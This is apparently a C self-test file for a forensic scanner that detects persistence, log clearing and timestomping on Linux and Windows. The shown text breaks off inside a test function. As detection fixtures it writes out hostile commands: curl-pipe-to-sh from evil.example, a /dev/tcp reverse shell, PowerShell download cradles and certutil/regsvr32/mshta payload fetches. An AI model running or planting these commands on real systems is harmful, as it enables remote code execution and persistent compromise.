/* selftest_m5_deep_forensics.c — v3 M5-B 决赛深度取证扩展自检
 * （设计文档 §3.2.1 取证 deep 矩阵、§3.12、§3.13、§5.5）。
 * 暴露 void run_m5_deep_forensics_selftests(void)（由 tests/selftest.c
 * 的 run_selftests 接入）与 int m5_deep_forensics_selftest_failures(void)。
 * 全部用 /tmp mkdtemp 沙箱 + CCS_AUDIT_ROOT 假根构造夹具。
 *
 * 入口 fixture（ground truth）：
 * Linux deep：
 *   - systemd：evil.timer→evil.service（timer 链）、watch.path→watcher.service
 *     （path 触发）、orphan.timer→missing.service（unknown）、apt-daily
 *     timer/service（合法链对照）；
 *   - fileless：/home/athorne/.bashrc 的 shell-pipe 行
 *     （curl http://evil.example/x | sh）；
 *   - audit.log 序列 100,101,105,106,107-clear（缺口 102–104，首 seq 100>1）
 *     + auth.log.1 轮转行 → LOG-CLEAR-TRIPLE；
 *   - 批量时间戳：/home/athorne 3 文件共享 mtime 2026-11-29 18:15:00
 *     （ctime 各异）→ BATCH-TIMESTAMP；/usr/lib 3 文件共享
 *     2026-11-20 10:15:00 + dpkg.log 窗内 3 行 → EXCLUDED；
 *   - timestomp 三方：/home/athorne/stomped2.txt（mtime 2020-06-01，
 *     auth.log 有 athorne 事件近 ctime）→ TIMESTOMP-CROSS；
 *     /home/alice/stomped-backup.txt（同 mtime，无 alice 日志事件）
 *     → 无 CROSS（negative）；
 * Windows deep：
 *   - WMI：完整三元组（powershell -enc 消费端）+ 孤儿 filter +
 *     合法完整三元组（Program Files 代理）；
 *   - Run 键变体：RunOnce（powershell -enc）、Policies Run、
 *     IFEO（notepad.exe 调试器在用户目录 vs calc.exe 在 System32）、
 *     AppInit_DLLs（Load=1 vs Load=0）、Winlogon（Userinit 额外条目）；
 *   - 伪装名：服务 svch0st / 任务 svch0st（用户路径）vs
 *     Spooler / UpdateOrchestrator\Reboot（系统路径）；
 *   - Security.txt RecordID 100,101,105,106,107-clear,108,109
 *     （缺口 102–104，首 RecordID 100>1）→ RECORD-GAP + 三联；
 *   - 批量时间戳 + timestomp 对：athorne（日志佐证 ctime）vs bob
 *     （日志佐证 mtime 2020-06-01）；
 *   - 痕迹链：Windows evil.exe 跨 timeline+startup+procs（R3）。
 * Negative 对照（独立沙箱）：Windows 仅轮转日志（RecordID 连续、无清除）、
 * Linux 仅清除日志（无缺口、首 seq=1）→ 均不报三联，只记单信号。
 * 变异自证见 tests/m5-deep-mutation-notes.md（M1–M10）。
 *
 * 注意：utime 只能改 atime/mtime，ctime 恒为“现在”；共享 mtime 秒的
 * 文件之间 sleep(1) 建（ctime 须相差 >=1 秒，批量检测才触发）。
 * 未显式定时的文件用 scatter_rec() 散布 mtime，避免“现在”聚成假峰。
 * 日志相对时间：athorne 的近 ctime 日志事件用“现在-2 天”生成（与
 * 2026-11-29 固定日期无关），使 TIMESTOMP-CROSS 断言不依赖运行日期。
 */
#include <stdio.h>
#include "selftest.h" /* spath_register/spath_release/spath_free_all */
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <unistd.h>
#include <limits.h>
#include <pwd.h>
#include <time.h>
#include <utime.h>
#include <dirent.h>

#include "../src/util.h"
#include "../src/config.h"
#include "../src/engine/engine.h"
#include "../src/core/forensics.h"

static int g_pass = 0, g_fail = 0, g_skip = 0;

#define CHECK(cond) do { \
    if (cond) { g_pass++; printf("PASS %s:%d\n", __func__, __LINE__); } \
    else { g_fail++; printf("FAIL %s:%d  (%s)\n", __func__, __LINE__, #cond); } \
} while (0)

int m5_deep_forensics_selftest_failures(void) { return g_fail; }
int m5_deep_forensics_selftest_skips(void) { return g_skip; }

static char g_sandbox[PATH_MAX];
static char g_old_root[PATH_MAX];
static int g_had_old_root = 0;
static int g_cfgseq = 0;

static char *spath(const char *rel)
{
    char *p = str_fmt("%s/%s", g_sandbox, rel);
    spath_register(p);
    return p;
}

static void wfile(const char *path, const char *content)
{
    char *dir = xstrdup(path);
    char *slash = strrchr(dir, '/');
    if (slash) { *slash = '\0'; mkdir_p(dir, 0755); }
    free(dir);
    FILE *f = fopen(path, "wb");
    if (!f) { fprintf(stderr, "selftest_m5_deep_forensics: cannot write %s\n", path); exit(1); }
    fputs(content, f);
    fclose(f);
    chmod(path, 0644); /* deep17 umask 无关 */
}

static time_t mk_time(int year, int mon, int day, int hour, int min)
{
    struct tm tmv;
    memset(&tmv, 0, sizeof(tmv));
    tmv.tm_year = year - 1900;
    tmv.tm_mon = mon - 1;
    tmv.tm_mday = day;
    tmv.tm_hour = hour;
    tmv.tm_min = min;
    tmv.tm_isdst = -1;
    return mktime(&tmv);
}

static void set_mtime(const char *path, int year, int mon, int day, int hour, int min)
{
    time_t t = mk_time(year, mon, day, hour, min);
    struct utimbuf ub;
    ub.actime = t;
    ub.modtime = t;
    if (utime(path, &ub) != 0) {
        fprintf(stderr, "selftest_m5_deep_forensics: utime failed %s\n", path);
        exit(1);
    }
}

/* “现在-2 天”的 ISO 时间（Windows 事件行）与 syslog 时间（auth.log 行）。 */
static void iso_now_minus_days(char *buf, size_t n, int days)
{
    time_t t = time(NULL) - (time_t)days * 86400;
    struct tm tmv;
    localtime_r(&t, &tmv);
    strftime(buf, n, "%Y-%m-%d %H:%M:%S", &tmv);
}

static void syslog_now_minus_days(char *buf, size_t n, int days)
{
    time_t t = time(NULL) - (time_t)days * 86400;
    struct tm tmv;
    localtime_r(&t, &tmv);
    strftime(buf, n, "%b %d %H:%M:%S", &tmv);
}

typedef int (*fr_fn)(const struct forensics_opts *, FILE *);

static char *capture(fr_fn fn, struct forensics_opts *o, int *rc_out)
{
    FILE *tmp = tmpfile();
    if (!tmp) { fprintf(stderr, "selftest_m5_deep_forensics: tmpfile failed\n"); exit(1); }
    int rc = fn(o, tmp);
    if (rc_out) *rc_out = rc;
    rewind(tmp);
    struct sbuf sb;
    sb_init(&sb);
    char buf[4096];
    size_t r;
    while ((r = fread(buf, 1, sizeof(buf), tmp)) > 0) sb_addn(&sb, buf, r);
    fclose(tmp);
    return sb.buf;
}

static int contains(const char *hay, const char *needle)
{
    return hay && needle && strstr(hay, needle) != NULL;
}

static int count_occurrences(const char *hay, const char *needle)
{
    if (!hay || !needle || !*needle) return 0;
    int n = 0;
    const char *p = hay;
    while ((p = strstr(p, needle)) != NULL) { n++; p++; }
    return n;
}

static void set_cfg(const char *text)
{
    char name[32];
    snprintf(name, sizeof(name), "cfg%d.conf", g_cfgseq++);
    char *p = spath(name);
    wfile(p, text);
    if (cfg_load(p) != 0) {
        fprintf(stderr, "selftest_m5_deep_forensics: cfg_load failed\n");
        exit(1);
    }
    spath_release(p);
}

/* 把 mtime 落在 2026-12-01 之后的全部常规文件散布到 2026-10-01 起
 * 每 5 小时一个时刻（各占不同时刻），避免“现在”时刻聚成假峰。 */
static int g_scatter_idx = 0;

static void scatter_rec(const char *dir)
{
    DIR *d = opendir(dir);
    if (!d) return;
    struct dirent *de;
    while ((de = readdir(d)) != NULL) {
        if (strcmp(de->d_name, ".") == 0 || strcmp(de->d_name, "..") == 0)
            continue;
        char *child = str_fmt("%s/%s", dir, de->d_name);
        struct stat st;
        if (lstat(child, &st) != 0) { free(child); continue; }
        if (S_ISDIR(st.st_mode) && !S_ISLNK(st.st_mode)) {
            scatter_rec(child);
        } else if (S_ISREG(st.st_mode)) {
            if (st.st_mtime > mk_time(2026, 12, 1, 0, 0)) {
                time_t t = mk_time(2026, 10, 1, 0, 0) +
                           (time_t)g_scatter_idx * 5 * 3600;
                g_scatter_idx++;
                struct utimbuf ub;
                ub.actime = t;
                ub.modtime = t;
                utime(child, &ub);
            }
        }
        free(child);
    }
    closedir(d);
}

/* ---- 纯函数：记录缺口 / 三联真值表 / 批量分组 / timestomp 三方 ---- */

static void test_record_gaps(void)
{
    struct forensics_record_gap gaps[8];
    long long r1[] = { 100, 101, 105, 106, 107 };
    int n = forensics_record_gaps(r1, 5, gaps, 8);
    CHECK(n == 1);
    if (n == 1) {
        CHECK(gaps[0].start_record == 102);
        CHECK(gaps[0].end_record == 104);
        CHECK(gaps[0].missing == 3);
    }
    /* 倒序/重复不计缺口。 */
    long long r2[] = { 105, 103, 104, 104, 105 };
    CHECK(forensics_record_gaps(r2, 5, gaps, 8) == 0);
    /* 连续记录无缺口；单条记录无缺口。 */
    long long r3[] = { 500, 501, 502 };
    CHECK(forensics_record_gaps(r3, 3, gaps, 8) == 0);
    long long r4[] = { 7 };
    CHECK(forensics_record_gaps(r4, 1, gaps, 8) == 0);
    /* 两处缺口。 */
    long long r5[] = { 10, 12, 20, 21 };
    n = forensics_record_gaps(r5, 4, gaps, 8);
    CHECK(n == 2);
    if (n == 2) {
        CHECK(gaps[0].start_record == 11 && gaps[0].missing == 1);
        CHECK(gaps[1].start_record == 13 && gaps[1].end_record == 19 &&
              gaps[1].missing == 7);
    }
    /* LLP64：RecordID 超 2^31 不饱和/不变负。 */
    long long r6[] = { 3000000000LL, 3000000002LL };
    n = forensics_record_gaps(r6, 2, gaps, 8);
    CHECK(n == 1 && gaps[0].start_record == 3000000001LL &&
          gaps[0].missing == 1);
    /* 空输入不崩溃。 */
    CHECK(forensics_record_gaps(NULL, 0, gaps, 8) == 0);
}

static void test_logclear_triple(void)
{
    CHECK(forensics_logclear_triple(1, 1, 1) == 1);
    CHECK(forensics_logclear_triple(1, 1, 0) == 0);
    CHECK(forensics_logclear_triple(1, 0, 1) == 0);
    CHECK(forensics_logclear_triple(0, 1, 1) == 0);
    CHECK(forensics_logclear_triple(0, 0, 0) == 0);
    CHECK(forensics_logclear_triple(1, 0, 0) == 0);
    CHECK(forensics_logclear_triple(0, 0, 1) == 0);
}

static void test_batch_groups(void)
{
    time_t t1 = mk_time(2026, 11, 29, 18, 15);
    time_t t2 = mk_time(2026, 11, 20, 10, 15);
    time_t t3 = mk_time(2026, 11, 25, 12, 0);
    struct forensics_time_point pts[9];
    /* 组 A：3 文件共享 mtime，ctime 各异 → 成组。 */
    pts[0].mtime = t1; pts[0].ctime = t1 + 100;
    pts[1].mtime = t1; pts[1].ctime = t1 + 200;
    pts[2].mtime = t1; pts[2].ctime = t1 + 300;
    /* 组 B：仅 2 文件共享 mtime → 不足 3，不成组。 */
    pts[3].mtime = t2; pts[3].ctime = t2 + 100;
    pts[4].mtime = t2; pts[4].ctime = t2 + 200;
    /* 组 C：3 文件共享 mtime，但 ctime 全相同（同秒正常创建）→ 不成组。 */
    pts[5].mtime = t3; pts[5].ctime = t3 + 50;
    pts[6].mtime = t3; pts[6].ctime = t3 + 50;
    pts[7].mtime = t3; pts[7].ctime = t3 + 50;
    /* 单文件。 */
    pts[8].mtime = mk_time(2026, 11, 1, 9, 0);
    pts[8].ctime = pts[8].mtime;
    struct forensics_batch_group groups[8];
    int n = forensics_batch_groups(pts, 9, groups, 8);
    CHECK(n == 1);
    if (n == 1) {
        CHECK(groups[0].mtime == t1);
        CHECK(groups[0].n_files == 3);
        CHECK(groups[0].n_ctime_distinct == 3);
    }
    CHECK(forensics_batch_groups(NULL, 0, groups, 8) == 0);
}

static void test_timestomp_cross(void)
{
    time_t mt = mk_time(2020, 6, 1, 12, 0);
    time_t ct = mk_time(2026, 11, 29, 18, 0);
    /* 第三方佐证 ctime（7 天内）→ 报警。 */
    CHECK(forensics_timestomp_cross(mt, ct, mk_time(2026, 11, 28, 12, 0),
                                    (time_t)-1) == 1);
    /* 第三方佐证 mtime（7 天内）→ 不报警（备份恢复/归档解压）。 */
    CHECK(forensics_timestomp_cross(mt, ct, mk_time(2020, 6, 2, 12, 0),
                                    (time_t)-1) == 0);
    /* 第三方未知 → 不报警（只记 M4 的 TIMESTOMP? 注记）。 */
    CHECK(forensics_timestomp_cross(mt, ct, (time_t)-1, (time_t)-1) == 0);
    /* journal 佐证 ctime（log 未知）→ 报警。 */
    CHECK(forensics_timestomp_cross(mt, ct, (time_t)-1,
                                    mk_time(2026, 11, 27, 12, 0)) == 1);
    /* ctime−mtime < 30 天 → 不报警（即使日志近 ctime）。 */
    CHECK(forensics_timestomp_cross(mk_time(2026, 11, 1, 12, 0), ct,
                                    mk_time(2026, 11, 28, 12, 0),
                                    (time_t)-1) == 0);
    /* 第三方在 ctime 7 天外（8 天）→ 不报警。 */
    CHECK(forensics_timestomp_cross(mt, ct, mk_time(2026, 11, 21, 12, 0),
                                    (time_t)-1) == 0);
}

/* ---- 纯函数：fileless 分类 / 名称距离 / WMI 三元组 ---- */

static void test_fileless_classify(void)
{
    char kind[48];
    /* powershell 系。 */
    CHECK(forensics_fileless_classify("powershell.exe -enc SQBFAFg=", kind, sizeof(kind)) == 1);
    CHECK(strcmp(kind, "powershell-encoded") == 0);
    CHECK(forensics_fileless_classify("powershell -Command \"(New-Object Net.WebClient).DownloadString('http://x/y')\"", kind, sizeof(kind)) == 1);
    CHECK(strcmp(kind, "powershell-download") == 0);
    CHECK(forensics_fileless_classify("powershell -c IEX (New-Object Net.WebClient).DownloadString('http://x/y')", kind, sizeof(kind)) == 1);
    CHECK(strcmp(kind, "powershell-download") == 0); /* download 优先于 iex */
    CHECK(forensics_fileless_classify("powershell -c iex (New-Object Net.WebClient).DownloadFile('http://x/y','C:\\t\\y')", kind, sizeof(kind)) == 1);
    CHECK(forensics_fileless_classify("powershell -EncodedCommand SQBFAFg=", kind, sizeof(kind)) == 1);
    CHECK(strcmp(kind, "powershell-encoded") == 0);
    CHECK(forensics_fileless_classify("pwsh -enc SQBFAFg=", kind, sizeof(kind)) == 1);
    /* 解释器 + 远程载荷。 */
    CHECK(forensics_fileless_classify("mshta http://evil.example/x.hta", kind, sizeof(kind)) == 1);
    CHECK(strcmp(kind, "mshta-remote") == 0);
    CHECK(forensics_fileless_classify("wscript //e:vbs http://x/y.vbs", kind, sizeof(kind)) == 1);
    CHECK(strcmp(kind, "wscript-remote") == 0);
    CHECK(forensics_fileless_classify("rundll32 javascript:\"\\..\\mshtml,RunHTMLApplication \";document.write()", kind, sizeof(kind)) == 1);
    CHECK(strcmp(kind, "rundll32-script") == 0);
    CHECK(forensics_fileless_classify("bitsadmin /transfer job http://x/y.exe C:\\Temp\\y.exe", kind, sizeof(kind)) == 1);
    CHECK(strcmp(kind, "bitsadmin-download") == 0);
    CHECK(forensics_fileless_classify("certutil -urlcache -f http://x/y.exe C:\\Temp\\y.exe", kind, sizeof(kind)) == 1);
    CHECK(strcmp(kind, "certutil-download") == 0);
    CHECK(forensics_fileless_classify("regsvr32 /s /i:http://x/y.sct scrobj.dll", kind, sizeof(kind)) == 1);
    CHECK(strcmp(kind, "regsvr32-script") == 0);
    /* shell 系。 */
    CHECK(forensics_fileless_classify("curl http://evil.example/x | sh", kind, sizeof(kind)) == 1);
    CHECK(strcmp(kind, "shell-pipe-download") == 0);
    CHECK(forensics_fileless_classify("bash -c 'echo aGVsbG8= | base64 -d | sh'", kind, sizeof(kind)) == 1);
    CHECK(strcmp(kind, "shell-base64-pipe") == 0);
    CHECK(forensics_fileless_classify("sh -i >& /dev/tcp/10.0.0.1/4444 0>&1", kind, sizeof(kind)) == 1);
    CHECK(strcmp(kind, "shell-dev-tcp") == 0);
    /* negatives：仅解释器 / 仅下载工具 / 普通命令 / 空。 */
    CHECK(forensics_fileless_classify("powershell -File C:\\Scripts\\backup.ps1", kind, sizeof(kind)) == 0);
    CHECK(forensics_fileless_classify("curl https://example.com/file.zip -o file.zip", kind, sizeof(kind)) == 0);
    CHECK(forensics_fileless_classify("notepad.exe C:\\notes.txt", kind, sizeof(kind)) == 0);
    CHECK(forensics_fileless_classify("C:\\Windows\\System32\\svchost.exe -k netsvcs", kind, sizeof(kind)) == 0);
    CHECK(forensics_fileless_classify("", kind, sizeof(kind)) == 0);
    CHECK(forensics_fileless_classify(NULL, kind, sizeof(kind)) == 0);
}

static void test_name_distance(void)
{
    CHECK(forensics_name_distance("svch0st", "svchost") == 1);
    CHECK(forensics_name_distance("spooler", "spoolsv") == 2);
    CHECK(forensics_name_distance("explorer", "explorer") == 0);
    CHECK(forensics_name_distance("SVCH0ST", "svchost") == 1); /* 不区分大小写 */
    CHECK(forensics_name_distance("svchost", "lsass") > 2);
    CHECK(forensics_name_distance("", "svchost") == 7);
    CHECK(forensics_name_distance(NULL, "svchost") == 7); /* NULL 按空串计 */
    CHECK(forensics_name_distance(NULL, NULL) == 0);
}

static void test_wmi_triple(void)
{
    CHECK(forensics_wmi_triple_complete("F", "C", "B") == 1);
    CHECK(forensics_wmi_triple_complete("", "C", "B") == 0);
    CHECK(forensics_wmi_triple_complete("F", "", "B") == 0);
    CHECK(forensics_wmi_triple_complete("F", "C", "") == 0);
    CHECK(forensics_wmi_triple_complete("", "", "") == 0);
    CHECK(forensics_wmi_triple_complete(NULL, "C", "B") == 0);
}

/* ---- 纯函数：痕迹链关联（合成条目，规则表锁定） ---- */

static struct forensic_entry mk_ent(const char *section, const char *time_s,
                                    const char *user, const char *path,
                                    const char *detail)
{
    struct forensic_entry e;
    e.section = (char *)section;
    e.time_s = (char *)time_s;
    e.user = (char *)user;
    e.path = (char *)path;
    e.detail = (char *)detail;
    e.confidence = -1;
    return e;
}

static void test_chains_synthetic(void)
{
    /* R1：同对象 + 同用户 + 24h 内（timeline+startup+procs 三节）。 */
    {
        struct forensic_entry ents[3];
        ents[0] = mk_ent("timeline", "2026-11-29 18:10:00", "athorne",
                         "C:/Users/athorne/evil.exe", "mtime=2026-11-29 18:10:00");
        ents[1] = mk_ent("startup", "2026-11-29 18:12:00", "athorne",
                         "C:/Users/athorne/evil.exe", "service EvilSvc path=C:/Users/athorne/evil.exe");
        ents[2] = mk_ent("procs", "2026-11-29 18:15:00", "athorne",
                         "C:/Users/athorne/evil.exe", "name=evil.exe listen=[TCP:4444 ]");
        FILE *tmp = tmpfile();
        int n = forensics_trace_chains(ents, 3, tmp);
        rewind(tmp);
        struct sbuf sb;
        sb_init(&sb);
        char buf[2048];
        size_t r;
        while ((r = fread(buf, 1, sizeof(buf), tmp)) > 0) sb_addn(&sb, buf, r);
        fclose(tmp);
        CHECK(n == 1);
        CHECK(contains(sb.buf, "rule=R1"));
        CHECK(contains(sb.buf, "object=evil.exe"));
        CHECK(contains(sb.buf, "user=athorne"));
        CHECK(contains(sb.buf, "sections=3 (timeline+startup+procs)"));
        free(sb.buf);
    }
    /* R2：同用户 + ≥3 节 + 24h 内（不同对象）。 */
    {
        struct forensic_entry ents[3];
        ents[0] = mk_ent("timeline", "2026-11-29 18:10:00", "bob",
                         "/home/bob/a.txt", "mtime=2026-11-29 18:10:00");
        ents[1] = mk_ent("users", "2026-11-29 18:12:00", "bob",
                         "/home/bob", "user bob not in authorized list");
        ents[2] = mk_ent("logs", "2026-11-29 18:15:00", "bob",
                         "/var/log/auth.log", "Accepted password for bob");
        FILE *tmp = tmpfile();
        int n = forensics_trace_chains(ents, 3, tmp);
        rewind(tmp);
        struct sbuf sb;
        sb_init(&sb);
        char buf[2048];
        size_t r;
        while ((r = fread(buf, 1, sizeof(buf), tmp)) > 0) sb_addn(&sb, buf, r);
        fclose(tmp);
        CHECK(n == 1);
        CHECK(contains(sb.buf, "rule=R2"));
        CHECK(contains(sb.buf, "object=bob"));
        CHECK(contains(sb.buf, "user=bob"));
        free(sb.buf);
    }
    /* R2 变体：已知时间 <2 个时 window=unknown，仍成链。 */
    {
        struct forensic_entry ents[3];
        ents[0] = mk_ent("timeline", "2026-11-29 18:10:00", "carol",
                         "/home/carol/x.txt", "mtime=2026-11-29 18:10:00");
        ents[1] = mk_ent("users", "unknown", "carol",
                         "/home/carol", "user carol not in authorized list");
        ents[2] = mk_ent("startup", "unknown", "carol",
                         "/home/carol/.bashrc", "startup file");
        FILE *tmp = tmpfile();
        int n = forensics_trace_chains(ents, 3, tmp);
        rewind(tmp);
        struct sbuf sb;
        sb_init(&sb);
        char buf[2048];
        size_t r;
        while ((r = fread(buf, 1, sizeof(buf), tmp)) > 0) sb_addn(&sb, buf, r);
        fclose(tmp);
        CHECK(n == 1);
        CHECK(contains(sb.buf, "rule=R2"));
        CHECK(contains(sb.buf, "window=2026-11-29 18:10:00"));
        free(sb.buf);
    }
    /* R3：同对象、时间全 unknown → window=unknown。 */
    {
        struct forensic_entry ents[2];
        ents[0] = mk_ent("timeline", "unknown", "dave",
                         "/home/dave/evil2.exe", "mtime=unknown");
        ents[1] = mk_ent("startup", "unknown", "unknown",
                         "/home/dave/evil2.exe", "service path=/home/dave/evil2.exe");
        FILE *tmp = tmpfile();
        int n = forensics_trace_chains(ents, 2, tmp);
        rewind(tmp);
        struct sbuf sb;
        sb_init(&sb);
        char buf[2048];
        size_t r;
        while ((r = fread(buf, 1, sizeof(buf), tmp)) > 0) sb_addn(&sb, buf, r);
        fclose(tmp);
        CHECK(n == 1);
        CHECK(contains(sb.buf, "rule=R3"));
        CHECK(contains(sb.buf, "object=evil2.exe"));
        CHECK(contains(sb.buf, "window=unknown"));
        CHECK(contains(sb.buf, "user=unknown") || contains(sb.buf, "user=dave"));
        free(sb.buf);
    }
    /* R3 变体：同对象但时间跨度 >24h → 不成 R1，退为 R3。 */
    {
        struct forensic_entry ents[2];
        ents[0] = mk_ent("timeline", "2026-11-29 18:10:00", "erin",
                         "/home/erin/evil3.exe", "mtime=2026-11-29 18:10:00");
        ents[1] = mk_ent("startup", "2026-12-01 18:10:00", "erin",
                         "/home/erin/evil3.exe", "service path=/home/erin/evil3.exe");
        FILE *tmp = tmpfile();
        int n = forensics_trace_chains(ents, 2, tmp);
        rewind(tmp);
        struct sbuf sb;
        sb_init(&sb);
        char buf[2048];
        size_t r;
        while ((r = fread(buf, 1, sizeof(buf), tmp)) > 0) sb_addn(&sb, buf, r);
        fclose(tmp);
        CHECK(n == 1);
        CHECK(contains(sb.buf, "rule=R3"));
        CHECK(!contains(sb.buf, "rule=R1"));
        free(sb.buf);
    }
    /* negative：同用户、时间 >24h、不同对象 → 无链。 */
    {
        struct forensic_entry ents[3];
        ents[0] = mk_ent("timeline", "2026-11-29 18:10:00", "frank",
                         "/home/frank/a.txt", "mtime=2026-11-29 18:10:00");
        ents[1] = mk_ent("users", "2026-12-01 18:10:00", "frank",
                         "/home/frank", "user frank");
        ents[2] = mk_ent("logs", "2026-12-01 18:15:00", "frank",
                         "/var/log/auth.log", "login frank");
        FILE *tmp = tmpfile();
        int n = forensics_trace_chains(ents, 3, tmp);
        fclose(tmp);
        CHECK(n == 0);
    }
    /* negative：单节对象 → 无链。 */
    {
        struct forensic_entry ents[1];
        ents[0] = mk_ent("timeline", "2026-11-29 18:10:00", "grace",
                         "/home/grace/only.txt", "mtime=2026-11-29 18:10:00");
        FILE *tmp = tmpfile();
        int n = forensics_trace_chains(ents, 1, tmp);
        fclose(tmp);
        CHECK(n == 0);
    }
    /* 空输入不崩溃。 */
    {
        FILE *tmp = tmpfile();
        int n = forensics_trace_chains(NULL, 0, tmp);
        fclose(tmp);
        CHECK(n == 0);
    }
}

/* ---- Linux deep fixture（ground truth 见文件头） ---- */
static void build_linux_deep_fixture(void)
{
    cfg_reset();
    set_cfg("[profile.effective]\n"
            "checks.scenario_baseline.expected_values.expected_users = alice\n");

    char *p = spath("etc/passwd");
    wfile(p, "root:x:0:0:root:/root:/bin/bash\n"
             "alice:x:1000:1000:Alice:/home/alice:/bin/bash\n"
             "athorne:x:1001:1001:Athorne:/home/athorne:/bin/bash\n");
    spath_release(p);
    p = spath("etc/group");
    wfile(p, "root:x:0:\nsudo:x:27:alice\n");
    spath_release(p);
    p = spath("etc/machine-id");
    wfile(p, "0123456789abcdef0123456789abcdef\n");
    set_mtime(p, 2026, 1, 1, 0, 0);
    spath_release(p);

    /* systemd：timer 链、path 触发、孤儿 timer、合法链对照。 */
    p = spath("etc/systemd/system/evil.service");
    wfile(p, "[Unit]\nDescription=Evil\n[Service]\nExecStart=/bin/sh -c 'curl http://evil.example/x | sh'\n");
    spath_release(p);
    p = spath("etc/systemd/system/evil.timer");
    wfile(p, "[Unit]\nDescription=Evil timer\n[Timer]\nOnCalendar=*-*-* 03:00:00\nUnit=evil.service\n");
    spath_release(p);
    p = spath("etc/systemd/system/watcher.service");
    wfile(p, "[Unit]\nDescription=Watcher\n[Service]\nExecStart=/usr/bin/watcher\n");
    spath_release(p);
    p = spath("etc/systemd/system/watch.path");
    wfile(p, "[Unit]\nDescription=Watch inbox\n[Path]\nPathChanged=/home/athorne/inbox\nUnit=watcher.service\n");
    spath_release(p);
    p = spath("etc/systemd/system/orphan.timer");
    wfile(p, "[Unit]\nDescription=Orphan timer\n[Timer]\nOnCalendar=daily\nUnit=missing.service\n");
    spath_release(p);
    p = spath("etc/systemd/system/apt-daily.service");
    wfile(p, "[Unit]\nDescription=APT daily\n[Service]\nExecStart=/usr/lib/apt/apt.systemd.daily\n");
    spath_release(p);
    p = spath("etc/systemd/system/apt-daily.timer");
    wfile(p, "[Unit]\nDescription=APT daily timer\n[Timer]\nOnCalendar=daily\nUnit=apt-daily.service\n");
    spath_release(p);

    /* fileless：athorne .bashrc 的 shell-pipe 行（合法行对照在内）。 */
    p = spath("home/athorne/.bashrc");
    wfile(p, "export PATH=$PATH:/home/athorne/bin\n"
             "curl http://evil.example/x | sh\n");
    set_mtime(p, 2026, 11, 29, 18, 5);
    spath_release(p);
    p = spath("home/alice/.bashrc");
    wfile(p, "export PATH=$PATH:/home/alice/bin\n");
    set_mtime(p, 2026, 11, 29, 18, 5);
    spath_release(p);

    /* 批量时间戳：/home/athorne 3 文件共享 mtime 18:15:00（ctime 各异）。 */
    static const char *batch_home[] = {
        "home/athorne/batch1.txt", "home/athorne/batch2.txt",
        "home/athorne/batch3.txt", NULL
    };
    for (int i = 0; batch_home[i]; i++) {
        if (i > 0) sleep(1); /* ctime 须相差 >=1 秒 */
        p = spath(batch_home[i]);
        wfile(p, "batch\n");
        set_mtime(p, 2026, 11, 29, 18, 15);
        spath_release(p);
    }
    /* 批量安装对照：/usr/lib 3 文件共享 mtime 10:15:00（ctime 各异）。 */
    static const char *batch_sys[] = {
        "usr/lib/upd1.so", "usr/lib/upd2.so", "usr/lib/upd3.so", NULL
    };
    for (int i = 0; batch_sys[i]; i++) {
        if (i > 0) sleep(1);
        p = spath(batch_sys[i]);
        wfile(p, "lib\n");
        set_mtime(p, 2026, 11, 20, 10, 15);
        spath_release(p);
    }
    /* dpkg.log：窗 [10:15, 11:15) 内 3 行 → 排除成立。 */
    p = spath("var/log/dpkg.log");
    wfile(p, "2026-11-20 10:16:00 install foo:amd64 1.0\n"
             "2026-11-20 10:20:00 install bar:amd64 2.0\n"
             "2026-11-20 10:30:00 install baz:amd64 3.0\n");
    spath_release(p);

    /* timestomp 对：athorne（有日志事件）vs alice（无日志事件）。 */
    p = spath("home/athorne/stomped2.txt");
    wfile(p, "stomped\n");
    set_mtime(p, 2020, 6, 1, 12, 0);
    spath_release(p);
    p = spath("home/alice/stomped-backup.txt");
    wfile(p, "backup\n");
    set_mtime(p, 2020, 6, 1, 12, 0);
    spath_release(p);

    /* auth.log：失败登录 + sudo + 近 ctime 的 athorne 成功登录（现在-2 天，
     * 使 CROSS 断言不依赖运行日期）；无 alice 事件（negative）。 */
    char reltime[32];
    syslog_now_minus_days(reltime, sizeof(reltime), 2);
    p = spath("var/log/auth.log");
    char *auth = str_fmt("Nov 29 18:00:00 host sshd[123]: Failed password for athorne from 10.0.0.5 port 22 ssh2\n"
                         "Nov 29 18:10:00 host sudo: athorne : TTY=pts/0 ; PWD=/home/athorne ; USER=root ; COMMAND=/bin/bash\n"
                         "%s host sshd[999]: Accepted password for athorne from 10.0.0.5 port 22 ssh2\n",
                         reltime);
    wfile(p, auth);
    free(auth);
    spath_release(p);
    /* auth.log.1：轮转文件有行（残留索引）。 */
    p = spath("var/log/auth.log.1");
    wfile(p, "Nov 28 10:00:00 host sshd[111]: Accepted password for athorne from 10.0.0.5 port 22 ssh2\n");
    spath_release(p);

    /* audit.log：序列 100,101,105,106,107-clear（缺口 102–104）。 */
    char epoch[16];
    p = spath("var/log/audit/audit.log");
    struct sbuf ab;
    sb_init(&ab);
    static const struct { long seq; int h; int m; int clear; } audit_rows[] = {
        { 100, 18, 0, 0 }, { 101, 18, 5, 0 }, { 105, 18, 10, 0 },
        { 106, 18, 15, 0 }, { 107, 18, 20, 1 },
    };
    for (size_t i = 0; i < sizeof(audit_rows) / sizeof(audit_rows[0]); i++) {
        snprintf(epoch, sizeof(epoch), "%lld",
                 (long long)mk_time(2026, 11, 29, audit_rows[i].h, audit_rows[i].m));
        sb_addf(&ab, "type=SYSCALL msg=audit(%s:%ld): arch=c000003e syscall=59 success=yes%s\n",
                epoch, audit_rows[i].seq,
                audit_rows[i].clear ? " audit log cleared" : "");
    }
    wfile(p, ab.buf ? ab.buf : "");
    sb_free(&ab);
    spath_release(p);

    g_scatter_idx = 0;
    scatter_rec(g_sandbox);
}

static void test_startup_linux_deep(void)
{
    struct forensics_opts o;
    memset(&o, 0, sizeof(o));
    int rc = 0;
    char *out = capture(forensics_run_startup, &o, &rc);
    CHECK(rc >= 0);
    /* timer 链与 path 触发。 */
    CHECK(contains(out, "timer=evil.timer -> service=evil.service"));
    CHECK(contains(out, "path-unit=watch.path"));
    CHECK(contains(out, "-> service=watcher.service"));
    CHECK(contains(out, "timer=apt-daily.timer -> service=apt-daily.service"));
    /* 孤儿 timer：目标 service 不在本目录 → unknown。 */
    CHECK(contains(out, "timer=orphan.timer"));
    CHECK(contains(out, "missing.service"));
    CHECK(contains(out, "unknown"));
    /* fileless：.bashrc 的 shell-pipe 行只报告、不判定。 */
    CHECK(contains(out, "FILELESS-CANDIDATE: shell-pipe-download"));
    CHECK(contains(out, "只报告，不判定为确定后门"));
    /* 合法 .bashrc 行不标 fileless（alice 的 .bashrc 只有合法行，不打印）。 */
    CHECK(!contains(out, "alice/bin"));
